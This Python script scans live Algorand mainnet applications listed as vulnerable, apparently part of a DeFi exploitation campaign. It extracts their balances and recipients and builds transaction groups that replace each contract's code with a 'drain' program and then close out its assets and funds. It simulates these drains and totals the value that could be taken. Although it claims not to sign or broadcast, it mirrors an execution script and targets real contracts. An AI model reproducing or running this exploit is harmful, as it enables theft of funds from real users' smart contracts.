#!/usr/bin/env python3
"""Reproduce EX-155 live state fetch + simulation (read-only; no signing/broadcast).
Outputs live_state_final.json and exploit_simulation_final.json in this directory.
Reads the verified 91 sibling target ids from siblings_new_valuable.json.
"""
import json, urllib.request, base64, re, concurrent.futures, time, hashlib, os
from algosdk import transaction, encoding
from algosdk.v2client import algod, models
OUT = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(OUT, '..', '..', '..', '..', '..'))
ALG = 'https://mainnet-api.algonode.cloud'; IDX = 'https://mainnet-idx.algonode.cloud'
c = algod.AlgodClient('', ALG, headers={'User-Agent': 'Mozilla/5.0'})
def get(u, timeout=30):
    req = urllib.request.Request(u, headers={'User-Agent': 'Mozilla/5.0'})
    return json.loads(urllib.request.urlopen(req, timeout=timeout).read())
def disasm(ap):
    req = urllib.request.Request(f'{ALG}/v2/teal/disassemble', data=ap, headers={'content-type': 'application/octet-stream', 'User-Agent': 'Mozilla/5.0'})
    return json.loads(urllib.request.urlopen(req, timeout=30).read())['result']
def app_addr(appid):
    d = hashlib.new('sha512_256', b'appID' + appid.to_bytes(8, 'big')).digest()
    chk = hashlib.new('sha512_256', d).digest()[-4:]
    return base64.b32encode(d + chk).decode().rstrip('=')
def comp(s): return base64.b64decode(c.compile(s)['result'])
DRAIN_TEAL = open(os.path.join(OUT, '..', 'broadcast', 'drain_program.teal')).read()
CLEAR_TEAL = '#pragma version 6\nint 1\nreturn\n'
def main():
    known = json.load(open(os.path.join(ROOT, 'research/campaigns/remaining-defi-categories/waves/wave_23/work/compx-streaming/data/compx_vuln_summary.json')))['vulnerable']
    sib = json.load(open(os.path.join(OUT, 'siblings_new_valuable.json')))
    new_ids = [x['appid'] for x in sib['new_targets']]
    all_ids = [x['appid'] for x in known] + new_ids
    st = get(ALG + '/v2/status'); pin = st['last-round']; blk = get(f'{ALG}/v2/blocks/{pin}')['block']
    def fetch_one(appid):
        o = {'appid': appid, 'app_account': app_addr(appid)}
        a = get(f'{ALG}/v2/applications/{appid}')
        p = a.get('params', {})
        if p:
            ap = base64.b64decode(p['approval-program'])
            o.update({'app_present': True, 'creator': p.get('creator'), 'approval_program_b64': p['approval-program'], 'approval_len': len(ap), 'approval_sha16': hashlib.sha256(ap).hexdigest()[:16], 'has3119': '3119' in ap.hex()})
        else:
            o['app_present'] = False
        ac = get(f'{ALG}/v2/accounts/{o["app_account"]}')
        if 'amount' in ac:
            o.update({'account_present': True, 'algo_microalgos': ac['amount'], 'min_balance_microalgos': ac.get('min-balance', 0), 'asset_holdings': [{'asset_id': x['asset-id'], 'amount': x['amount'], 'is_frozen': x.get('is-frozen', False)} for x in ac.get('assets', [])]})
        else: o['account_present'] = False
        return o
    with concurrent.futures.ThreadPoolExecutor(max_workers=12) as ex: rows = list(ex.map(fetch_one, all_ids))
    def parse(row):
        if not row.get('app_present') or not row.get('account_present'): return None
        assets = row.get('asset_holdings', [])
        if not assets and row['algo_microalgos'] <= row['min_balance_microalgos']: return None
        teal = disasm(base64.b64decode(row['approval_program_b64']))
        recip = None; kind = None
        m = re.search(r'bytecblock 0x([0-9a-fA-F]{64})', teal)
        if m and 'itxn_field AssetReceiver' in teal: recip = m.group(1); kind = 'sweeper_95'
        if recip is None:
            lines = teal.splitlines()
            for i, l in enumerate(lines):
                mm = re.search(r'pushbytes 0x([0-9a-fA-F]{64})', l)
                if mm:
                    nxt = ' '.join(lines[i+1:i+4])
                    if 'AssetReceiver' in nxt: recip = mm.group(1); kind = 'fixed_asset'; break
                    if 'Receiver' in nxt: recip = mm.group(1); kind = 'fixed_algo'; break
        if recip is None and re.search(r'txn\s+Sender\s+itxn_field\s+AssetReceiver', teal): kind = 'sender_asset'
        if kind is None: return None
        row = dict(row)
        row.update({'legacy_kind': kind, 'legacy_recipient_hex': recip, 'legacy_recipient': encoding.encode_address(bytes.fromhex(recip)) if recip else None, 'excess_microalgo': row['algo_microalgos'] - row['min_balance_microalgos']})
        return row
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex: parsed = [r for r in ex.map(parse, rows) if r]
    raw = {'fetched_at_utc': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()), 'algod': ALG, 'pinned_round': pin, 'block': blk, 'apps_raw': rows, 'targets': [{k: v for k, v in p.items() if k != 'teal'} for p in parsed]}
    json.dump(raw, open(os.path.join(OUT, 'live_state_final.json'), 'w'), indent=1)
    # simulation (same construction as execute_compx.py)
    drain = comp(DRAIN_TEAL); clear = comp(CLEAR_TEAL); now = int(time.time())
    need = sorted({a['asset_id'] for p in parsed for a in p.get('asset_holdings', [])})
    senders = {}
    for aid in need:
        cands = ['BNFIREKGRXEHCFOEQLTX3PU5SUCMRKDU7WHNBGZA4SXPW42OAHZBP7BPHY']
        try:
            b = get(f'{IDX}/v2/assets/{aid}/balances?limit=1000')
            cands += [r['address'] for r in sorted(b['balances'], key=lambda x: -x['amount']) if r['amount'] > 0]
        except Exception: pass
        for cand in cands[:100]:
            try:
                ac = get(f'{ALG}/v2/accounts/{cand}')
                if ac.get('amount', 0) >= 3000000 and 'auth-addr' not in ac and any(z['asset-id'] == aid for z in ac.get('assets', [])):
                    senders[aid] = cand; break
            except Exception: continue
    def sim_one(p):
        aid = p['asset_holdings'][0]['asset_id']; sender = senders[aid]; kind = p['legacy_kind']
        def attempt(nv):
            sp = c.suggested_params(); sp.fee = 2000; sp.flat_fee = True
            spu = c.suggested_params(); spu.fee = 3000 if kind == 'sweeper_95' else 2000; spu.flat_fee = True
            accounts = [p['legacy_recipient']] if p['legacy_recipient'] else []
            note = None if kind in ('sweeper_95', 'sender_asset') else nv.to_bytes(8, 'big')
            txns = [transaction.ApplicationUpdateTxn(sender, spu, p['appid'], drain, clear, note=note, accounts=accounts, foreign_assets=[aid]),
                    transaction.ApplicationNoOpTxn(sender, sp, p['appid'], app_args=[b'close', aid.to_bytes(8, 'big')], foreign_assets=[aid]),
                    transaction.ApplicationNoOpTxn(sender, sp, p['appid'], app_args=[b'pay'])]
            transaction.assign_group_id(txns)
            signed = [transaction.SignedTransaction(x, b'') for x in txns]
            req = models.SimulateRequest(txn_groups=[models.SimulateRequestTransactionGroup(txns=signed)], round=sp.first, allow_empty_signatures=True)
            res = c.simulate_transactions(req); tg = res['txn-groups'][0]
            if tg.get('failure-message') or tg.get('group-error'): return None
            tr = tg['txn-results']; pay = None; close = None
            for idx, trr in enumerate(tr):
                for inn in trr.get('txn-result', {}).get('inner-txns', []):
                    tx = inn.get('txn', {}).get('txn', {})
                    if idx == 1: close = inn.get('asset-closing-amount')
                    if idx == 2 and tx.get('type') == 'pay': pay = tx.get('amt')
            return {'ok': True, 'appid': p['appid'], 'asset_id': aid, 'pay_microalgo': pay, 'close_amount': close, 'legacy_kind': kind, 'used_note': nv, 'group_fees': tg.get('group-fees-paid'), 'last_round': res.get('last-round')}
        r = attempt(0)
        if not r and kind not in ('sweeper_95', 'sender_asset'): r = attempt(now)
        return r or {'ok': False, 'appid': p['appid']}
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex: sims = list(ex.map(sim_one, parsed))
    ok = [s for s in sims if s.get('ok')]
    tok = {}
    for s in ok: tok[str(s['asset_id'])] = tok.get(str(s['asset_id']), 0) + (s['close_amount'] or 0)
    out = {'pinned_round': pin, 'drain_program_hex': drain.hex(), 'drain_teal': DRAIN_TEAL, 'clear_program_hex': clear.hex(), 'senders': senders, 'results': sims,
           'summary': {'targets': len(parsed), 'sim_ok': len(ok), 'sim_bad': len(sims) - len(ok), 'total_pay_microalgo': sum(s['pay_microalgo'] or 0 for s in ok), 'total_group_fees_microalgo': sum(s['group_fees'] for s in ok), 'tokens_closed': tok}}
    json.dump(out, open(os.path.join(OUT, 'exploit_simulation_final.json'), 'w'), indent=1)
    print('pin', pin, 'targets', len(parsed), 'sim_ok', len(ok))
if __name__ == '__main__': main()
